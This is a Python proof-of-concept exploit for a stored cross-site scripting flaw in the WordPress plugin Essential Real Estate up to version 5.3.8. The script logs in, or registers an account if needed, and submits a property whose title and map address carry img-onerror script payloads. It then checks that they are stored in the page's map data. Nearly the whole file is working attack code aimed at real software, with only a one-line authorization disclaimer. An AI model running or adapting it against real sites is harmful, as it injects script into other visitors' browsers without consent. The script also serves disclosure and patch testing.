#!/usr/bin/env python3
"""
Essential Real Estate <= 5.3.8 - Stored XSS via Property Title / Map Address

Usage (lab defaults):
    python3 poc.py --url=http://localhost/wordpress/new-property/

Usage (explicit credentials):
    python3 poc.py --url=http://target/wordpress/new-property/ \
        --username attacker --password 'P@ssw0rd'

The script:
  1. resolves the front-end "submit property" page,
  2. authenticates as an ERE Customer (or reuses the given credentials),
  3. submits a published property whose title/address contain the payload,
  4. prints the resulting property URL (open it, then click the map marker).

Only use this against systems you are authorized to test.
"""

from __future__ import annotations

import argparse
import html
import os
import re
import sys
from typing import Optional
from urllib.parse import urljoin, urlparse

try:
    import requests
except ImportError:
    sys.exit("[-] requests is required: python3 -m pip install requests")

PAYLOAD_TITLE = "&lt;img src=x onerror=alert(document.domain)&gt;"
PAYLOAD_ADDRESS = "&lt;img src=x onerror=alert(202)&gt;"

DEFAULT_USER = os.environ.get("ERE_USER", "attacker2")
DEFAULT_PASS = os.environ.get("ERE_PASS", "Attacker!123")

UA = (
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/126.0 Safari/537.36"
)


def log(msg: str) -> None:
    print(msg, flush=True)


def origin_of(url: str) -> str:
    p = urlparse(url)
    return f"{p.scheme}://{p.netloc}"


def site_root_from_url(url: str) -> str:
    """Best-effort guess at the WordPress root from a known ERE page URL."""
    p = urlparse(url)
    path = p.path.rstrip("/")
    for slug in ("new-property", "submit-property", "login", "register",
                 "my-properties", "my-profile", "wp-login.php", "wp-admin"):
        suffix = "/" + slug
        if path == suffix or path.endswith(suffix):
            path = path[: -len(suffix)] or "/"
            break
    return f"{p.scheme}://{p.netloc}{path}".rstrip("/")


def discover_base(session: requests.Session, target: str, timeout: int) -> str:
    """Find the WordPress installation root (supports sub-directory installs)."""
    guess = site_root_from_url(target)
    try:
        r = session.get(target, timeout=timeout)
    except requests.RequestException:
        return guess
    m = re.search(r'(https?://[^"\']+?)/(?:wp-content|wp-includes)/', r.text)
    if m:
        return m.group(1).rstrip("/")
    m = re.search(r'<link[^>]+rel=["\']https://api\.w\.org/["\'][^>]+href=["\']([^"\']+)',
                  r.text, flags=re.I)
    if m:
        return re.sub(r"/wp-json/?$", "", m.group(1)).rstrip("/")
    return guess


def input_value(page: str, name: str) -> Optional[str]:
    """Return the value of the first <input name="..."> in the page."""
    for tag in re.findall(r"<input\b[^>]*>", page, flags=re.I | re.S):
        if re.search(rf'name\s*=\s*["\']{re.escape(name)}["\']', tag, flags=re.I):
            m = re.search(r'value\s*=\s*["\']([^"\']*)["\']', tag, flags=re.I | re.S)
            if m:
                return html.unescape(m.group(1))
    return None


def has_submit_form(page: str) -> bool:
    return (
        'id="submit_property_form"' in page
        and "ere_submit_property_nonce_field" in page
    )


def find_submit_page(session: requests.Session, target: str, timeout: int) -> Optional[str]:
    """
    Accept either the submit page itself, the site root, or any page on the
    site from which the submit page can be discovered.
    """
    candidates = [target]
    base = site_root_from_url(target)
    for path in ("/new-property/", "/submit-property/", "/index.php/new-property/"):
        candidates.append(urljoin(base + "/", path.lstrip("/")))

    seen = set()
    for candidate in candidates:
        if candidate in seen:
            continue
        seen.add(candidate)
        try:
            r = session.get(candidate, timeout=timeout)
        except requests.RequestException:
            continue
        if has_submit_form(r.text):
            log(f"[+] Submit property page: {r.url}")
            return r.url

    # Last resort: scan the target page for a link to the submit page.
    try:
        r = session.get(target, timeout=timeout)
    except requests.RequestException:
        return None
    for m in re.finditer(r'href\s*=\s*["\']([^"\']+)["\']', r.text, flags=re.I):
        href = html.unescape(m.group(1))
        if "new-property" in href or "submit-property" in href:
            url = urljoin(r.url, href)
            if url in seen:
                continue
            seen.add(url)
            try:
                rr = session.get(url, timeout=timeout)
            except requests.RequestException:
                continue
            if has_submit_form(rr.text):
                log(f"[+] Submit property page: {rr.url}")
                return rr.url
    return None


def login_standard(session: requests.Session, base: str, username: str, password: str, timeout: int) -> bool:
    login_url = urljoin(base + "/", "wp-login.php")
    try:
        session.get(login_url, timeout=timeout)
        r = session.post(
            login_url,
            data={
                "log": username,
                "pwd": password,
                "wp-submit": "Log In",
                "redirect_to": urljoin(base + "/", "wp-admin/"),
                "testcookie": "1",
            },
            timeout=timeout,
            allow_redirects=True,
        )
    except requests.RequestException as exc:
        log(f"[-] wp-login error: {exc}")
        return False
    if any(c.name.startswith("wordpress_logged_in_") for c in session.cookies):
        log(f"[+] Logged in as {username!r} via wp-login.php")
        return True
    return False


def login_ajax(session: requests.Session, base: str, username: str, password: str, timeout: int) -> bool:
    login_page = urljoin(base + "/", "login/")
    try:
        r = session.get(login_page, timeout=timeout)
    except requests.RequestException:
        return False
    nonce = input_value(r.text, "ere_security_login")
    if not nonce:
        return False
    try:
        r = session.post(
            urljoin(base + "/", "wp-admin/admin-ajax.php"),
            data={
                "action": "ere_login_ajax",
                "user_login": username,
                "user_password": password,
                "ere_security_login": nonce,
            },
            timeout=timeout,
        )
        payload = r.json()
    except (requests.RequestException, ValueError):
        return False
    if payload.get("success") and any(
        c.name.startswith("wordpress_logged_in_") for c in session.cookies
    ):
        log(f"[+] Logged in as {username!r} via ere_login_ajax")
        return True
    log(f"[-] AJAX login failed: {payload.get('message')}")
    return False


def try_register(session: requests.Session, base: str, username: str, password: str,
                 email: str, timeout: int) -> bool:
    register_page = urljoin(base + "/", "register/")
    try:
        r = session.get(register_page, timeout=timeout)
    except requests.RequestException:
        return False
    nonce = input_value(r.text, "ere_register_security")
    if not nonce:
        return False
    data = {
        "action": "ere_register_ajax",
        "user_login": username,
        "user_email": email,
        "term_condition": "on",
        "ere_register_security": nonce,
    }
    if 'name="user_password"' in r.text:
        data.update({
            "user_password": password,
            "user_password_retype": password,
        })
    try:
        r = session.post(
            urljoin(base + "/", "wp-admin/admin-ajax.php"),
            data=data,
            timeout=timeout,
        )
        payload = r.json()
    except (requests.RequestException, ValueError):
        return False
    log(f"[*] Register response: {payload.get('message')}")
    if not payload.get("success"):
        return False
    if "activation link" in str(payload.get("message", "")).lower():
        log("[!] The target requires e-mail activation. Verify the account, then re-run")
        log(f"    with --username={username} --password='{password}'")
        return False
    return True


def submit_property(session: requests.Session, submit_url: str, title: str,
                    address: str, timeout: int) -> Optional[str]:
    try:
        r = session.get(submit_url, timeout=timeout)
    except requests.RequestException as exc:
        log(f"[-] Cannot open submit page: {exc}")
        return None

    if not has_submit_form(r.text):
        log("[-] Not logged in / no property form on the submit page.")
        return None

    nonce = input_value(r.text, "ere_submit_property_nonce_field")
    step = input_value(r.text, "step") or "0"
    form_name = input_value(r.text, "property_form") or "submit-property"
    if not nonce:
        log("[-] Could not extract the submit nonce.")
        return None

    data = {
        "property_form": form_name,
        "property_action": submit_url,
        "property_id": "0",
        "step": step,
        "ere_submit_property_nonce_field": nonce,
        "property_title": title,
        "property_des": "PoC property created by poc.py",
        "property_map_address": address,
        "property_country": "US",
        "property_price_short": "1000",
        "property_price_unit": "1",
        "lat": "1.2345",
        "lng": "2.3456",
        "submit_property": "Submit Property",
    }

    try:
        r = session.post(submit_url, data=data, timeout=timeout, allow_redirects=True)
    except requests.RequestException as exc:
        log(f"[-] Property submission failed: {exc}")
        return None

    if "access-denied" in r.url or "not_permission" in r.text:
        log("[-] The account is not allowed to submit properties.")
        return None

    # The successful flow ends on my-properties/?new_id=<ID>
    m = re.search(r"[?&]new_id=(\d+)", r.url)
    if not m:
        m = re.search(r"[?&]new_id=(\d+)", r.text)
    if not m:
        # Sometimes the property is created but the redirect is lost; take the
        # newest property link visible on "My Properties".
        log("[*] new_id not found in the response; scanning My Properties...")
        try:
            mp = session.get(urljoin(site_root_from_url(submit_url) + "/", "my-properties/"), timeout=timeout)
            ids = [int(x) for x in re.findall(r"[?&]p=(\d+)", mp.url + " " + mp.text)]
            ids += [int(x) for x in re.findall(r"/property/[^\"']*?(\d+)", mp.text)]
            if not ids:
                log("[-] Could not determine the new property ID.")
                return None
            return resolve_property_url(session, site_root_from_url(submit_url), ids[-1], timeout)
        except requests.RequestException:
            log("[-] Could not read My Properties.")
            return None

    prop_id = int(m.group(1))
    log(f"[+] Property submitted, ID={prop_id}")
    return resolve_property_url(session, site_root_from_url(submit_url), prop_id, timeout)


def resolve_property_url(session: requests.Session, base: str, prop_id: int, timeout: int) -> str:
    fallback = f"{base}/?p={prop_id}"
    try:
        r = session.get(fallback, timeout=timeout, allow_redirects=True)
        if "/property/" in r.url:
            return r.url
        return fallback
    except requests.RequestException:
        return fallback


def verify(session: requests.Session, prop_url: str, timeout: int) -> bool:
    try:
        r = session.get(prop_url, timeout=timeout)
    except requests.RequestException as exc:
        log(f"[-] Could not verify the property page: {exc}")
        return False
    m = re.search(r'data-location\s*=\s*["\'](.*?)["\']', r.text, flags=re.I | re.S)
    if not m:
        log("[-] data-location not found on the property page.")
        return False
    decoded = html.unescape(m.group(1))
    ok_title = "onerror=alert(document.domain)" in decoded
    ok_addr = "onerror=alert(202)" in decoded
    log(f"[*] Stored title payload in data-location : {'YES' if ok_title else 'NO'}")
    log(f"[*] Stored address payload in data-location: {'YES' if ok_addr else 'NO'}")
    return ok_title and ok_addr


def parse_args(argv=None) -> argparse.Namespace:
    p = argparse.ArgumentParser(
        description="Stored XSS PoC for Essential Real Estate <= 5.3.8 (property title/map address).",
    )
    p.add_argument("--url", required=True,
                   help="Target submit-property page, e.g. http://host/wordpress/new-property/ "
                        "(the site root also works)")
    p.add_argument("--username", default=DEFAULT_USER,
                   help=f"ERE Customer username (default: {DEFAULT_USER})")
    p.add_argument("--password", default=DEFAULT_PASS,
                   help="ERE Customer password (default: lab value or $ERE_PASS)")
    p.add_argument("--email", default="ere-poc@example.com",
                   help="E-mail used only with --register")
    p.add_argument("--register", action="store_true",
                   help="Create a new account if login fails (may require e-mail activation)")
    p.add_argument("--title-payload", default=PAYLOAD_TITLE,
                   help="Raw entity-encoded title payload")
    p.add_argument("--address-payload", default=PAYLOAD_ADDRESS,
                   help="Raw entity-encoded address payload")
    p.add_argument("--timeout", type=int, default=20, help="HTTP timeout (default: 20s)")
    p.add_argument("--insecure", action="store_true", help="Do not verify TLS certificates")
    return p.parse_args(argv)


def main(argv=None) -> int:
    args = parse_args(argv)
    session = requests.Session()
    session.headers.update({"User-Agent": UA})
    if args.insecure:
        session.verify = False

    log(f"[*] Target: {args.url}")
    base = discover_base(session, args.url, args.timeout)
    log(f"[*] WordPress root: {base}")

    # Authenticate first: the submit form is only rendered for logged-in ERE customers.
    authenticated = (
        login_standard(session, base, args.username, args.password, args.timeout)
        or login_ajax(session, base, args.username, args.password, args.timeout)
    )
    if not authenticated and args.register:
        if not try_register(session, base, args.username, args.password,
                            args.email, args.timeout):
            return 2
        authenticated = (
            login_standard(session, base, args.username, args.password, args.timeout)
            or login_ajax(session, base, args.username, args.password, args.timeout)
        )
    if not authenticated:
        log("[-] Login failed. Provide valid --username/--password or use --register.")
        return 2

    submit_url = find_submit_page(session, args.url, args.timeout)
    if not submit_url:
        log("[-] Could not find the property submission form.")
        log("    Pass the URL of the page containing [ere_submit_property], e.g. /new-property/.")
        return 1

    prop_url = submit_property(
        session, submit_url, args.title_payload, args.address_payload, args.timeout
    )
    if not prop_url:
        return 3

    log("")
    log("[+] Exploit stored. Open this URL in a browser:")
    log(f"    {prop_url}")
    log("[*] Then scroll to the map and click the property marker.")
    log("[*] The injected handlers fire when the map popup is rendered.")

    if verify(session, prop_url, args.timeout):
        log("[+] Verification: payload is present in the rendered data-location attribute.")
    else:
        log("[!] Could not fully verify the payload; check the URL manually.")
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        sys.exit(130)
